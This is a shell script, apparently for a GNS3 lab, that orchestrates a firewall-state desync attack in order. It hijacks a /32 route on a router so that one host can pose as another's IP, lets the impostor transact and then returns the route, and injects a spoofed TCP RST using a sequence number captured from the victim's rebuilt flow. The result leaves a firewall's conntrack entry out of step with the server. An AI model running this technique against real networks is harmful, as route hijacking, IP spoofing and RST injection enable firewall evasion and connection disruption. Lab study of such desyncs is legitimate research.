#!/bin/sh
# Runs the whole desync from the GNS3 VM shell, one shot, correct timing. It pushes
# the phase scripts and server.py into the right containers, starts the server, then
# walks the steps: toggle R2 so the forged identity points at A2, let A2 transact as
# A1 and get idle dropped, toggle back, have A1 rebuild the same flow through FW1,
# then fire A2's spoofed RST with the seq A1 just told us. Doing it in one script is
# what keeps phase 7 inside the server's idle window. Run phantom-config.sh and
# phantom-roles.sh first, and paste the two VyOS configs. The phase .py files and
# server.py must sit next to this script on the VM.
set -e
DIR="$(cd "$(dirname "$0")" && pwd)"
SPORT=40000; DPORT=9000; IDLE=10

n() { docker ps --format '{{.Names}}' | grep -m1 "GNS3\.$1\."; }
A1=$(n A1); A2=$(n A2); R2=$(n R2); SRV=$(n Server)

echo ">> pushing scripts into the nodes"
docker cp "$DIR/server.py"              "$SRV:/tmp/server.py"
docker cp "$DIR/phase2_a2_transact.py"  "$A2:/tmp/phase2.py"
docker cp "$DIR/phase7_a2_rst.py"       "$A2:/tmp/phase7.py"
docker cp "$DIR/phase6_a1_scapy.py"     "$A1:/tmp/phase6.py"

echo ">> (re)starting the server with idle=${IDLE}s"
docker exec "$SRV" pkill -f /tmp/server.py 2>/dev/null || true
sleep 1
docker exec -d "$SRV" python3 /tmp/server.py --idle "$IDLE"
sleep 1

echo ">> step 1, R2 points the forged identity at A2 (the better route broadcast)"
docker exec "$R2" ip route replace 10.1.1.10/32 via 10.1.4.2

echo ">> step 2, A2 opens the connection to the server as A1 and transacts"
docker exec "$A2" python3 /tmp/phase2.py --sport "$SPORT" --dport "$DPORT"

echo ">> step 5, A1 reclaims the path, R2 drops the /32"
docker exec "$R2" ip route del 10.1.1.10/32 via 10.1.4.2 2>/dev/null || true
sleep 3

echo ">> step 6, A1 rebuilds the same flow through FW1"
OUT=$(docker exec "$A1" python3 /tmp/phase6.py --sport "$SPORT" --dport "$DPORT")
echo "$OUT"
SEQ=$(echo "$OUT" | sed -n 's/^RST_SEQ=//p' | head -1)
[ -n "$SEQ" ] || { echo "!! no seq from phase 6, stopping. See output above."; exit 1; }

echo ">> step 7, A2 fires the spoofed RST (seq=$SEQ) down the FW2 path"
docker exec "$A2" python3 /tmp/phase7.py --sport "$SPORT" --dport "$DPORT" --seq "$SEQ"

echo
echo ">> done. Check the split:"
echo "   server side (should be empty):"
docker exec "$SRV" ss -tan 2>/dev/null | grep ":$DPORT" || echo "     no :$DPORT socket, server closed it"
echo "   FW1 side, run this on the VyOS-1 console (telnet 5027):"
echo "     show conntrack table ipv4 | match 10.1.1.10"
echo "   ESTABLISHED on FW1 while the server shows nothing is the desync."
